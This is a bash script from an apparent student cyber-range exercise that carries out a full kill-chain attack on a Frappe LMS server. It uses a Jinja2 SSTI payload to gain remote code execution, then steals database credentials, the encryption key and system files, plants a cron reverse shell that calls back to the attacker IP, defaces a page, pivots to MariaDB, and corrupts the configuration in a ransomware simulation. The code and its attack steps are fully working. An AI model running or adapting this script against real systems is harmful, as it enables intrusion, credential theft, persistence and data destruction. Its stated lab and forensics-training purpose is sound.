#!/bin/bash
# ============================================================
# PKL BSSN Dit.KSS PM - Kelompok 11
# Cyber Kill Chain Attack Script - Frappe LMS (SSTI)
# Jalankan dari Kali (10.10.0.5)
# Target: LMS VM 10.10.0.10
# ============================================================

TARGET_IP="10.10.0.10"
TARGET="http://${TARGET_IP}"
ATTACKER_IP="10.10.0.5"
ATTACKER_PORT="4444"
DB_HOST="10.10.0.3"
ENDPOINT="/api/method/lms.api.course_search_preview"
LOG="attack_log_$(date +%Y%m%d_%H%M%S).txt"
LOOT_DIR="loot_$(date +%Y%m%d_%H%M%S)"
mkdir -p "$LOOT_DIR"

# ---- WARNA OUTPUT ----
RED='\033[0;31m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
BLUE='\033[0;34m'; CYAN='\033[0;36m'; NC='\033[0m'; BOLD='\033[1m'

log()   { echo -e "${GREEN}[$(date +%H:%M:%S)] $1${NC}" | tee -a "$LOG"; }
warn()  { echo -e "${YELLOW}[!] $1${NC}" | tee -a "$LOG"; }
loot()  { echo -e "${CYAN}[LOOT] $1${NC}" | tee -a "$LOG"; }
phase() {
    echo "" | tee -a "$LOG"
    echo -e "${BOLD}${BLUE}╔══════════════════════════════════════════╗${NC}" | tee -a "$LOG"
    echo -e "${BOLD}${BLUE}║  PHASE $1: $2${NC}" | tee -a "$LOG"
    echo -e "${BOLD}${BLUE}╚══════════════════════════════════════════╝${NC}" | tee -a "$LOG"
    echo "" | tee -a "$LOG"
    sleep 1
}

# ---- SSTI HELPER ----
# Eksekusi command via SSTI di endpoint course_search_preview
# CMD di-encode base64 untuk hindari konflik single-quote, pipe |, &&, >& di dalam Jinja2
ssti_exec() {
    local CMD="$1"
    local CMD_B64
    CMD_B64=$(printf '%s' "$CMD" | base64 -w 0)
    local PAYLOAD="{{''.__class__.__mro__[1].__subclasses__()[POPEN_IDX](['bash','-c','echo ${CMD_B64}|base64 -d|bash'],stdout=-1,stderr=-1).communicate()[0].decode('utf-8','ignore')}}"
    PAYLOAD="${PAYLOAD//POPEN_IDX/$POPEN_INDEX}"
    curl -s -X POST "${TARGET}${ENDPOINT}" \
        --data-urlencode "query=${PAYLOAD}" \
        -H "Content-Type: application/x-www-form-urlencoded" \
        --connect-timeout 5 --max-time 10 2>/dev/null \
        | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('message',d))" 2>/dev/null \
        || echo "ERROR"
}

# ============================================================
# PRE-FLIGHT: Cek koneksi dan temukan Popen index
# ============================================================
echo -e "${BOLD}${RED}"
echo "  ╔═══════════════════════════════════════════╗"
echo "  ║   PKL BSSN - CYBER KILL CHAIN DEMO        ║"
echo "  ║   Kelompok 11 - SSTI Attack on Frappe LMS  ║"
echo "  ╚═══════════════════════════════════════════╝"
echo -e "${NC}"

log "Target: $TARGET"
log "Attacker: $ATTACKER_IP"
log "Log: $LOG"
log "Loot dir: $LOOT_DIR"
echo ""

# Cek target online
log "Checking target availability..."
HTTP_STATUS=$(curl -s -o /dev/null -w "%{http_code}" --connect-timeout 5 "$TARGET")
if [ "$HTTP_STATUS" = "200" ] || [ "$HTTP_STATUS" = "302" ]; then
    log "Target is UP (HTTP $HTTP_STATUS)"
else
    warn "Target responded with HTTP $HTTP_STATUS"
fi

# Temukan Popen index secara dinamis
log "Finding subprocess.Popen index..."
POPEN_SEARCH=$(curl -s -X POST "${TARGET}${ENDPOINT}" \
    --data-urlencode "query={{[i for i,c in enumerate(''.__class__.__mro__[1].__subclasses__()) if 'Popen' in str(c)]}}" \
    -H "Content-Type: application/x-www-form-urlencoded" 2>/dev/null \
    | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('message',''))" 2>/dev/null)
log "Popen candidates: $POPEN_SEARCH"

# Ambil index pertama
POPEN_INDEX=$(echo "$POPEN_SEARCH" | tr -d '[]' | cut -d',' -f1 | tr -d ' ')
if [ -z "$POPEN_INDEX" ]; then
    warn "Could not find Popen dynamically, using default index 513"
    POPEN_INDEX=513
else
    log "Using Popen index: $POPEN_INDEX"
fi

echo "" | tee -a "$LOG"
sleep 1

# ============================================================
# PHASE 1: RECONNAISSANCE
# ============================================================
phase 1 "RECONNAISSANCE"

log "Running Nmap scan on $TARGET_IP..."
nmap -sV -sC "$TARGET_IP" -p 22,80,3306,8000,9000 \
    -oN "${LOOT_DIR}/recon_nmap.txt" 2>/dev/null
log "Nmap complete → ${LOOT_DIR}/recon_nmap.txt"

log "Enumerating web endpoints..."
curl -s "${TARGET}/api/method/" -o /dev/null -w "API endpoint: HTTP %{http_code}\n" | tee -a "$LOG"
curl -s "${TARGET}${ENDPOINT}" -o /dev/null -w "SSTI endpoint: HTTP %{http_code}\n" | tee -a "$LOG"

# ============================================================
# PHASE 2: WEAPONIZATION
# ============================================================
phase 2 "WEAPONIZATION"

log "Verifying SSTI vulnerability..."
SSTI_TEST=$(curl -s -X POST "${TARGET}${ENDPOINT}" \
    --data-urlencode "query={{7*7}}" 2>/dev/null \
    | python3 -c "import sys,json; print(json.load(sys.stdin).get('message',''))" 2>/dev/null)
log "SSTI Test (7*7): $SSTI_TEST"

if echo "$SSTI_TEST" | grep -q "49"; then
    log "✓ SSTI CONFIRMED: template expression evaluated (7*7=49)"
else
    warn "SSTI arithmetic test inconclusive"
fi

# Test class traversal
CLASS_TEST=$(curl -s -X POST "${TARGET}${ENDPOINT}" \
    --data-urlencode "query={{''.__class__}}" 2>/dev/null \
    | python3 -c "import sys,json; print(json.load(sys.stdin).get('message',''))" 2>/dev/null)
log "Class traversal: $CLASS_TEST"
echo "SSTI_INDEX=$POPEN_INDEX" > "${LOOT_DIR}/weaponization_notes.txt"
echo "ENDPOINT=${TARGET}${ENDPOINT}" >> "${LOOT_DIR}/weaponization_notes.txt"

# ============================================================
# PHASE 3: DELIVERY
# ============================================================
phase 3 "DELIVERY"

log "Delivering RCE payload..."
RCE_ID=$(ssti_exec "id")
log "id: $RCE_ID"

RCE_HOSTNAME=$(ssti_exec "hostname")
log "hostname: $RCE_HOSTNAME"

RCE_UNAME=$(ssti_exec "uname -a")
log "uname: $RCE_UNAME"

RCE_NETSTAT=$(ssti_exec "ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null")
log "Open ports:\n$RCE_NETSTAT"
echo "$RCE_NETSTAT" > "${LOOT_DIR}/target_netstat.txt"

loot "RCE confirmed as: $RCE_ID"

# ============================================================
# PHASE 4: EXPLOITATION
# ============================================================
phase 4 "EXPLOITATION"

log "Extracting sensitive data..."

# site_config.json = goldmine: db_password, enc_key
SITE_CONFIG=$(ssti_exec "cat /home/frappe/frappe-bench/sites/lms.localhost/site_config.json")
echo "$SITE_CONFIG" > "${LOOT_DIR}/site_config.json"
loot "site_config.json saved"

# Parse credentials
DB_PASS=$(echo "$SITE_CONFIG" | python3 -c "
import sys, json
try:
    d = json.loads(sys.stdin.read())
    print(d.get('db_password','NOT_FOUND'))
except: print('PARSE_ERROR')
" 2>/dev/null)
ENC_KEY=$(echo "$SITE_CONFIG" | python3 -c "
import sys, json
try:
    d = json.loads(sys.stdin.read())
    print(d.get('enc_key','NOT_FOUND'))
except: print('PARSE_ERROR')
" 2>/dev/null)
loot "db_password: $DB_PASS"
loot "enc_key: $ENC_KEY"

# /etc/passwd
PASSWD=$(ssti_exec "cat /etc/passwd | head -20")
echo "$PASSWD" > "${LOOT_DIR}/etc_passwd.txt"
loot "passwd saved (first 20 lines)"

# Environment variables
ENV_VARS=$(ssti_exec "env | grep -v 'LS_COLORS'")
echo "$ENV_VARS" > "${LOOT_DIR}/env_vars.txt"
loot "env vars saved"

# Network interfaces
IFCONFIG=$(ssti_exec "ip a 2>/dev/null || ifconfig 2>/dev/null")
echo "$IFCONFIG" > "${LOOT_DIR}/network_interfaces.txt"
loot "network interfaces saved"

# ============================================================
# PHASE 5: INSTALLATION (Persistence)
# ============================================================
phase 5 "INSTALLATION"

log "Installing persistence via cron backdoor..."
ssti_exec "(crontab -l 2>/dev/null; echo '* * * * * bash -i >& /dev/tcp/${ATTACKER_IP}/${ATTACKER_PORT} 0>&1') | crontab -" > /dev/null

# Verify cron was planted
sleep 2
CRON_CHECK=$(ssti_exec "crontab -l")
echo "$CRON_CHECK" > "${LOOT_DIR}/planted_crontab.txt"
if echo "$CRON_CHECK" | grep -q "$ATTACKER_IP"; then
    log "✓ Cron backdoor confirmed: $CRON_CHECK"
else
    warn "Cron may not have been planted: $CRON_CHECK"
fi
loot "Cron backdoor planted → callback to $ATTACKER_IP:$ATTACKER_PORT every minute"

# Plant webshell sebagai backup persistence
WEBSHELL_PATH="/home/frappe/frappe-bench/apps/lms/lms/www/status.html"
WEBSHELL_CONTENT='<!-- K11-WEBSHELL -->'
ssti_exec "echo '${WEBSHELL_CONTENT}' > ${WEBSHELL_PATH}" > /dev/null
log "Marker file planted at $WEBSHELL_PATH"

# ============================================================
# PHASE 6: COMMAND & CONTROL
# ============================================================
phase 6 "COMMAND & CONTROL"

log "Establishing control - defacing landing page..."

# Deface overlay (base64 to avoid quote hell)
DEFACE_B64=$(python3 -c "
import base64
html = '''<div id='k11-deface' style='position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.92);z-index:99999;display:flex;align-items:center;justify-content:center;font-family:monospace;'>
<div style='text-align:center;color:#00ff41;text-shadow:0 0 10px #00ff41;'>
<h1 style='font-size:4em;margin:0;'>&#9760; HACKED &#9760;</h1>
<h2 style='color:#ff4444;'>Kelompok 11 - BSSN Dit.KSS PM</h2>
<p style='font-size:1.2em;'>System Compromised via SSTI Vulnerability</p>
<p>Politeknik Siber dan Sandi Negara | Cyber Kill Chain Demo</p>
<p style='color:#ffff00;font-size:0.9em;'>$(date)</p>
</div></div>'''
print(base64.b64encode(html.encode()).decode())
")

ssti_exec "echo '${DEFACE_B64}' | base64 -d >> /home/frappe/frappe-bench/apps/lms/lms/www/landing.html" > /dev/null
log "Deface overlay injected"

# Lateral movement ke DB VM
log "Attempting lateral movement to DB (${DB_HOST})..."
PING_DB=$(ssti_exec "ping -c 2 $DB_HOST 2>&1 | tail -3")
log "DB ping: $PING_DB"

DB_USER=$(echo "$SITE_CONFIG" | python3 -c "import sys,json; d=json.loads(sys.stdin.read()); print(d.get('db_user',d.get('db_name','')))" 2>/dev/null)
DB_TABLES=$(ssti_exec "mysql -h mariadb -u ${DB_USER} -p${DB_PASS} ${DB_USER} -e 'SHOW TABLES;' 2>&1 | head -15")
log "DB lateral movement via mariadb host: $DB_TABLES"
echo "$DB_TABLES" > "${LOOT_DIR}/db_pivot_result.txt"
if echo "$DB_TABLES" | grep -q "tab"; then
    loot "✓ MariaDB accessed via Docker internal network (172.18.0.2)!"
    loot "DB tables dumped → ${LOOT_DIR}/db_pivot_result.txt"
else
    warn "DB access failed: $DB_TABLES"
fi

# ============================================================
# PHASE 7: ACTIONS ON OBJECTIVES (Ransomware Simulation)
# ============================================================
phase 7 "ACTIONS ON OBJECTIVES"

log "Simulating ransomware - corrupting DB credentials..."

# Backup dulu (attacker perspective)
ssti_exec "cp /home/frappe/frappe-bench/sites/lms.localhost/site_config.json /tmp/.site_config_backup.json" > /dev/null

# Corrupt site_config.json (ransomware) — ssti_exec sudah handle base64 encoding
ssti_exec "python3 -c \"
import json
cfg_path = '/home/frappe/frappe-bench/sites/lms.localhost/site_config.json'
with open(cfg_path) as f: cfg = json.load(f)
cfg['db_password'] = 'RANSOMWARE_ENCRYPTED_X9kL2mP8v'
cfg['enc_key'] = 'RANSOMWARE_KEY_ENCRYPTED_DO_NOT_DELETE'
with open(cfg_path, 'w') as f: json.dump(cfg, f, indent=2)
print('ENCRYPTED')
\"" > /dev/null
log "✓ site_config.json corrupted - Frappe DB connection broken"

# Ransom note
RANSOM=$(ssti_exec "cat > /home/frappe/frappe-bench/sites/lms.localhost/RANSOM_NOTE.txt << 'EOF'
======================================
  YOUR SYSTEM HAS BEEN COMPROMISED
======================================
Encrypted by: Kelompok 11 - BSSN
Date: $(date)

Semua konfigurasi database telah dienkripsi.
Sistem LMS tidak dapat terhubung ke database.

Ini adalah simulasi ransomware untuk keperluan:
PKL BSSN Dit.KSS PM - Politeknik Siber dan Sandi Negara

CATATAN: Ini BUKAN serangan nyata. Ini demonstrasi
Cyber Kill Chain dalam lingkungan lab terkontrol.

Untuk restore: jalankan forensic_restore.sh
======================================
EOF")
log "Ransom note dropped"

# Verify damage
VERIFY=$(ssti_exec "grep db_password /home/frappe/frappe-bench/sites/lms.localhost/site_config.json")
log "Verify corruption: $VERIFY"

# ============================================================
# ATTACK SUMMARY
# ============================================================
echo "" | tee -a "$LOG"
echo -e "${RED}${BOLD}" | tee -a "$LOG"
echo "  ╔════════════════════════════════════════════╗" | tee -a "$LOG"
echo "  ║         ATTACK COMPLETE - KELOMPOK 11      ║" | tee -a "$LOG"
echo "  ╚════════════════════════════════════════════╝" | tee -a "$LOG"
echo -e "${NC}" | tee -a "$LOG"

echo -e "${CYAN}Loot files:${NC}"
ls -la "${LOOT_DIR}/"
echo ""
echo -e "${CYAN}Attack log:${NC} $LOG"
echo ""
echo -e "${YELLOW}Forensic evidence ditanam di:${NC}"
echo "  [Wazuh]  → Check alerts rule 100202 (SSTI) dan 100500 (scanner)"
echo "  [Cron]   → Backdoor di crontab container lms-frappe-1"
echo "  [Web]    → Deface di landing.html"
echo "  [Files]  → /home/frappe/frappe-bench/sites/lms.localhost/RANSOM_NOTE.txt"
echo "  [Config] → site_config.json dikorupsi (ransomware)"
echo "  [DB]     → Lateral movement ke $DB_HOST (port 3306)"
echo ""
echo -e "${GREEN}Siap untuk Blue Team forensics!${NC}"
echo -e "  → docker export lms-frappe-1 untuk Autopsy"
echo -e "  → dd if=/dev/sda untuk FTK Imager"
